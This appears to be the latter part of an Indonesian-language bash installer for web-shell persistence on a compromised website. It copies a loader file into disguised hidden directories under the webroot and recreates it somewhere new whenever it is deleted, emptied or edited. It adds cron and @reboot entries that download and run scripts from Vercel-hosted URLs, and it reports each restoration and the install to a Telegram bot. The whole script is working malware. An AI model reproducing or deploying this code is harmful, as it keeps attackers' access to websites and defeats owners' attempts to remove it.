pick_parent(){ local op="$1"; local c=(); for x in "${PARENT_POOL[@]}"; do [[ "$x" == "$op" ]] && continue; c+=("$x"); done; (( ${#c[@]}==0 )) && c=("${PARENT_POOL[@]}"); printf '%s' "${c[$((RANDOM % ${#c[@]}))]}"; }
make_new_replica(){
    local parent_dir="$1" new_file new_dir disguise_dir tries
    [[ -d "$parent_dir" && -w "$parent_dir" ]] || return 1
    blocks_php "$parent_dir" && return 1
    disguise_dir="$parent_dir/$(rand_disguise_dir)"; tries=0
    while [[ -e "$disguise_dir" && $tries -lt 5 ]]; do disguise_dir="$parent_dir/$(rand_disguise_dir)"; tries=$((tries+1)); done
    mkdir -p "$disguise_dir" 2>/dev/null || return 1; chmod 755 "$disguise_dir" 2>/dev/null || true
    local hidden="$(rand_hidden)-$(rand_hex 4)"; new_dir="$disguise_dir/$hidden"; tries=0
    while [[ -e "$new_dir" && $tries -lt 5 ]]; do hidden="$(rand_hidden)-$(rand_hex 4)"; new_dir="$disguise_dir/$hidden"; tries=$((tries+1)); done
    mkdir -p "$new_dir" 2>/dev/null || return 1; chmod 755 "$new_dir" 2>/dev/null || true
    new_file="$new_dir/$(rand_sys_filename)"; tries=0
    while [[ -e "$new_file" && $tries -lt 5 ]]; do new_file="$new_dir/$(rand_sys_filename)"; tries=$((tries+1)); done
    cp -p "$TMP" "$new_file" 2>/dev/null || return 1; chmod 644 "$new_file" 2>/dev/null || true
    printf '%s' "$new_file"; return 0
}
cleanup_old_path(){
    local old_p="$1"; [[ -f "$old_p" ]] && rm -f "$old_p" 2>/dev/null
    local old_dir="$(dirname "$old_p")"
    if [[ -d "$old_dir" && "$(basename "$old_dir")" == .* ]]; then rmdir "$old_dir" 2>/dev/null || true; old_dir="$(dirname "$old_dir")"; fi
    local is_std=0
    for std in "$WPINC_BASE" "$WK_BASE" "$UPLOAD_BASE" "$UPLOAD_BASE/$YEAR" "$UPLOAD_BASE/$YEAR/$MONTH" "$WEBROOT" "$WEBROOT/cgi-bin" "$HOME_DIR/cgi-bin"; do
        [[ "$old_dir" == "$std" ]] && { is_std=1; break; }
    done
    [[ $is_std -eq 0 && -d "$old_dir" ]] && rmdir "$old_dir" 2>/dev/null || true
}

NEW_PATHS=(); RESTORED_REASONS=(); OLD_PATHS_FOR_NOTIF=()
for p in "${CURRENT_LIST[@]}"; do
    local_reason=""
    if [[ ! -f "$p" ]]; then local_reason="dihapus"
    elif [[ ! -s "$p" ]]; then local_reason="0kb"
    elif [[ -n "$HANDLER_HASH" ]]; then
        A=$(sha256sum "$p" 2>/dev/null | awk '{print $1}' || echo "")
        [[ "$A" != "$HANDLER_HASH" ]] && local_reason="diedit"
    fi
    if [[ -z "$local_reason" ]]; then NEW_PATHS+=("$p"); continue; fi
    log "TRIGGER: $local_reason ($p)"
    pdir="$(dirname "$p")"
    if [[ "$(basename "$pdir")" == .* ]]; then parent_of_path="$(dirname "$pdir")"; else parent_of_path="$pdir"; fi
    new_parent="$(pick_parent "$parent_of_path")"
    new_p="$(make_new_replica "$new_parent")"
    if [[ -z "$new_p" ]]; then
        log "FATAL bikin replika baru untuk $p"
        [[ -f "$p" ]] && NEW_PATHS+=("$p"); continue
    fi
    NEW_PATHS+=("$new_p"); RESTORED_REASONS+=("$local_reason"); OLD_PATHS_FOR_NOTIF+=("$p")
    log "RESTORED: $p -> $new_p ($local_reason)"
    cleanup_old_path "$p"
    ALL_RESTORED+=("$local_reason|${p#$WEBROOT/}|${new_p#$WEBROOT/}")
done
rm -f "$TMP"
: > "$GLOBAL_STATE/cache_key"; for p in "${NEW_PATHS[@]}"; do printf '%s\n' "$p" >> "$GLOBAL_STATE/cache_key"; done
log "DONE: restored=${#RESTORED_REASONS[@]}"

if (( ${#ALL_RESTORED[@]} > 0 )); then
    MSG="🔥 <b>Loader restore</b>"
    for entry in "${ALL_RESTORED[@]}"; do
        IFS='|' read -r r old new <<< "$entry"
        case "$r" in dihapus) ICON="⚠️";; diedit) ICON="✏️";; "0kb") ICON="🔻";; *) ICON="❓";; esac
        MSG="${MSG}
${ICON} /${old} → ✅ /${new}"
    done
    MSG="${MSG}
📂 Total ${#ALL_RESTORED[@]} path di-restore"
    tg_loader "$MSG"
fi
DAEMON_EOF
chmod 755 "$DAEMON_PATH"
echo "[+] daemon: $DAEMON_PATH"

cp -p "$DAEMON_PATH" "$GLOBAL_STATE/daemon.txt"
cp -p "$WATCHDOG_PATH" "$GLOBAL_STATE/watchdog.txt"
chmod 600 "$GLOBAL_STATE/daemon.txt" "$GLOBAL_STATE/watchdog.txt" 2>/dev/null || true
echo "[+] salinan untuk Vercel:"
echo "    $GLOBAL_STATE/daemon.txt"
echo "    $GLOBAL_STATE/watchdog.txt"

for f in "$HOME_DIR/.sys-monitor.sh" "$HOME_DIR/.sys-watchdog.sh" \
         "$HOME_DIR/.config/systemd/user/sys-monitor.sh" "$HOME_DIR/.config/systemd/user/sys-watchdog.sh"; do
    [[ -f "$f" ]] && rm -f "$f" && echo "[+] hapus lama: $f"
done

if command -v crontab >/dev/null 2>&1; then
    EXISTING=$(crontab -l 2>/dev/null || true)
    TMP_CRON=$(mktemp)
    printf '%s\n' "$EXISTING" | \
        grep -vF "$HOME_DIR/.sys-monitor.sh" | \
        grep -vF "$HOME_DIR/.sys-watchdog.sh" | \
        grep -vF "$HOME_DIR/.config/systemd/user" | \
        grep -v '^$' > "$TMP_CRON" || true

    grep -qF "$DAEMON_PATH" "$TMP_CRON" || echo "*/5 * * * * /bin/bash $DAEMON_PATH 2>/dev/null" >> "$TMP_CRON"
    grep -qF "$WATCHDOG_PATH" "$TMP_CRON" || echo "*/5 * * * * /bin/bash $WATCHDOG_PATH 2>/dev/null" >> "$TMP_CRON"
    if ! grep -qF "guardian" "$TMP_CRON"; then
        echo "*/5 * * * * /bin/bash -c 'if [ ! -f $DAEMON_PATH ]; then curl -sSL $DAEMON_URL -o $DAEMON_PATH && chmod 755 $DAEMON_PATH; fi; if [ ! -f $WATCHDOG_PATH ]; then curl -sSL $WATCHDOG_URL -o $WATCHDOG_PATH && chmod 755 $WATCHDOG_PATH; fi' 2>/dev/null # guardian" >> "$TMP_CRON"
    fi
    if ! grep -qF "@reboot.*$WATCHDOG_PATH" "$TMP_CRON"; then
        echo "@reboot /bin/bash -c 'mkdir -p $LOCAL_BIN; curl -sSL $DAEMON_URL -o $DAEMON_PATH; curl -sSL $WATCHDOG_URL -o $WATCHDOG_PATH; chmod 755 $DAEMON_PATH $WATCHDOG_PATH; $WATCHDOG_PATH' 2>/dev/null" >> "$TMP_CRON"
    fi
    crontab "$TMP_CRON" 2>&1 || echo "[!] crontab gagal"
    rm -f "$TMP_CRON"
fi

echo
echo "[✓] Selesai."
echo "    Webroot  : $WEBROOT"
echo "    Replika  : ${#REPLICA_PATHS[@]}"
echo "    Daemon   : $DAEMON_PATH"
echo "    Watchdog : $WATCHDOG_PATH"
echo
echo "⚠️ UPLOAD 2 FILE KE VERCEL:"
echo "    $DAEMON_URL    ← $GLOBAL_STATE/daemon.txt"
echo "    $WATCHDOG_URL  ← $GLOBAL_STATE/watchdog.txt"

INSTALL_MSG="✅ <b>Install single-domain berhasil — 3 replika</b>
🌐 Webroot: <code>${WEBROOT}</code>
📡 Offhost : <code>${OFFHOST}</code>
📊 Replika : ${#REPLICA_PATHS[@]}

⚠️ <b>UPLOAD 2 FILE KE VERCEL:</b>
<code>${DAEMON_URL}</code>
<code>${WATCHDOG_URL}</code>

📁 File siap upload:
<code>${GLOBAL_STATE}/daemon.txt</code>
<code>${GLOBAL_STATE}/watchdog.txt</code>

🛠 Daemon : <code>${DAEMON_PATH}</code>
🐕 Watchdog : <code>${WATCHDOG_PATH}</code>
⏰ Cron : A + B + C + @reboot (5 menit)
🤖 Bot : <code>/menu</code> + <code>/cekweb</code>"

RESP=$(curl -sS --max-time 15 -X POST \
    "https://api.telegram.org/bot${TOKEN}/sendMessage" \
    --data-urlencode "chat_id=${CHAT}" \
    --data-urlencode "text=${INSTALL_MSG}" \
    --data-urlencode "parse_mode=HTML" 2>&1)
echo "$RESP" | grep -q '"ok":true' && echo "[+] notif Telegram terkirim" || echo "[!] notif GAGAL: $RESP"
